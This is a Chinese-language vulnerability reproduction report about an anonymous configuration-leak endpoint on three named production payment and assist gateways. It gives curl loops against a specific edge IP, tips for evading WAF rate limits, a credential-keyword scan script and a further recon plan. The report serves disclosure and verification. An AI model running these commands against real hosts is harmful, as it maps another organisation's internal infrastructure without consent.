# 生产 SDP 业务网关族 匿名 /$gaea/js-conf 泄露全量运行时配置（内部服务地图）

## 0. 现象与适用面
- 目标：sdp.cn.ndhy.com 域下的 gaea/Spring 业务网关（本例三台生产主机，同一边缘 180.184.143.133）：
  - paper-bank-gateway（支付/券网关）
  - auxo-pay-gateway（支付网关）
  - assist-gw（辅助网关）
- 缺陷：`GET /$gaea/js-conf`（前端运行时配置接口）对**完全匿名**请求返回 200，且未做字段裁剪。
- 回显量化（实测）：

| Host | HTTP | bytes | 配置键 | 唯一内部主机 | env |
|---|---|---|---|---|---|
| paper-bank-gateway | 200 | 120958 | 1636 | 626 | product |
| auxo-pay-gateway | 200 | 120957 | 1633 | 628 | product |
| assist-gw | 200 | 121984 | 1641 | 626 | product |

- 泄露内容：626–628 个内部服务 FQDN（学习/考试/支付/租户/工单/管理面等全族）+ 各应用 API 契约与版本键 + `env=product`；键名同时带 test/vlab 等非生产环境坐标 ⇒ 跨环境拓扑一起泄露。
- 定级：精确匹配 `password|passwd|pwd|secret|accessKey|secretKey|jdbc|redis|mysql|mongo|credential|privateKey|appKey` → **0 命中**（初筛 29 个命中均为正则 `sk` 误撞 "task"），无 `manage.defaultPwd`，故为拓扑级信息泄露 = medium，不是凭据暴露。

## 1. 前置条件
1. 出口能直连边缘 `180.184.143.133:443`（普通公网即可；实测独立 VPS 出口 134.122.169.32）。
2. 本机若有 mitm/企业代理必须 `--noproxy '*'`；python 侧 `requests.Session().trust_env = False`。走 CONNECT 代理常直接 502 / 0 字节，属假阴性。
3. 用 `--resolve` 把域名钉到该边缘、SNI 保持 = Host。DNS 可能指向别的边缘，直接按 DNS 打会落 `no Route matched`，误判「主机不存在」。
4. 不需要任何账号 / Cookie / Authorization / SDP 头。
5. 请求间隔 ≥4s（前置 WAF 对频率敏感，过密返 403/410）。

## 2. 主判据：匿名读三台配置
```bash
IP=180.184.143.133
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36'
for H in paper-bank-gateway.sdp.cn.ndhy.com auxo-pay-gateway.sdp.cn.ndhy.com assist-gw.sdp.cn.ndhy.com; do
  echo "== $H"
  curl -sk --noproxy '*' -m 20 -A "$UA" --resolve "$H:443:$IP" \
    -D "/tmp/$H.hdr"  'https://'"$H"'/$gaea/js-conf' -o "/tmp/$H.body" \
    -w '%{http_code} %{size_download} %{content_type}\n'
  head -c 60 "/tmp/$H.body"; echo
  sleep 4.5
done
```
期望：
- `200 1209xx application/javascript;charset=UTF-8`
- body 以 `var gaea_js_config = {` 开头，JSON 可解析
- 响应头 `server: kong/3.11.0.2-enterprise-edition`

注意 `$gaea` 的 `$` 会被 shell 吃掉：要么写 `'/$gaea/js-conf'` 整段单引号，要么 `/\$gaea/js-conf`。

## 3. 量化泄露规模 + 定级（必做）
```bash
python3 - <<'PY'
import json,re,urllib.parse,glob
pat=re.compile(r'(passw|passwd|pwd|secret|access_?key|secret_?key|appsecret|jdbc|redis|mysql|mongo|sms|credential|private_?key|app_?key)',re.I)
for f in glob.glob('/tmp/*.sdp.cn.ndhy.com.body'):
    s=open(f,encoding='utf-8',errors='ignore').read()
    m=re.search(r'\{.*\}',s,re.S)
    if not m: print(f,'NO JSON',len(s)); continue
    d=json.loads(m.group(0))
    hosts={urllib.parse.urlparse(v).hostname for v in d.values() if isinstance(v,str)}
    hosts.discard(None)
    hits=[k for k in d if pat.search(k)]
    print(f, 'bytes',len(s),'keys',len(d),'hosts',len(hosts),
          'env', {d[k] for k in d if k.endswith('.env')} or '-',
          'precise_hits',len(hits), hits[:8])
PY
```
判定：
- `keys` 千级、`hosts` 数百级、`env=product` ⇒ 生产内部服务地图泄露；
- `precise_hits=0` ⇒ medium（拓扑级）；
- 若命中明文口令/密钥/JDBC/默认管理口令 ⇒ 升级为凭据暴露，按单点验证，**禁止喷洒**。

## 4. 负控（区分「显式放行」与「通配兜底」）
```bash
H=paper-bank-gateway.sdp.cn.ndhy.com
for P in /zzq33008rand7 /js-conf /config.js; do
  curl -sk --noproxy '*' -m 20 -A "$UA" --resolve "$H:443:$IP" \
    "https://$H$P" -o /tmp/neg.body -w "$P %{http_code} %{size_download}\n"
  sleep 4.5
done
```
实测：上述三者均 `200 / 8892B`，body 是 gaea 错误页
`The product[null_null_null] has not opened the "<service>" service`
—— 与 120958B 的配置体截然不同 ⇒ 配置只从 `/$gaea/js-conf` 一个入口回吐。

同族对照（说明不是全域通配，而是各主机独立配置）：
- `elearning-tenant-api.sdp.cn.ndhy.com` 同路径 → `403 {"host_id":"...","code":"WAF/ACCESS_DENIED","detail":"Message:Access is denied ... AppName:elearning-tenant-api"}`（403 体本身泄露 host_id / AppName，属路径级拦截且顺带泄露上游标识）；
- `organization.sdp.cn.ndhy.com` 同路径 → `404 {"message":"no Route matched with those values"}`（Kong 无路由）。
- 同轮横向其余 37 台同族主机：19 台 WAF 403（403 体泄露上游 pod IP）、16 台 Kong 404 无路由、2 台应用层 404。

## 5. 常见失败原因
1. 走平台/企业 CONNECT 代理 → 502 或 0 字节，假阴性；换可直连出口 + `--noproxy '*'`。
2. 未 `--resolve` 或 SNI≠Host → 落默认路由 / no Route matched，误判主机不存在；换同族已知可用边缘 IP。
3. `$gaea` 被 shell 吃掉 → 请求退化为 `//gaea/js-conf`。
4. 请求过密 → WAF 403/410 并丢 Host；降到 ≥4s 纯 GET。
5. 只看 status 不看 size/content-type → 把 8892B 的 gaea 错误页当成命中（关键区分点就是 ~120KB vs 8892B）。
6. 把 626–628 个主机名当成「已打穿」——本类条目只证明配置读取面匿名可读，未取得任何后端权限。

## 6. 后续（按授权）
拿唯一主机清单做只读探活/指纹（同族 js-conf、根路径、Kong TraceID 等），保持单 Host 间隔 ≥4s；对 payment/bank 类主机优先核验是否存在 `manage.defaultPwd` 一类字段再决定是否升级。
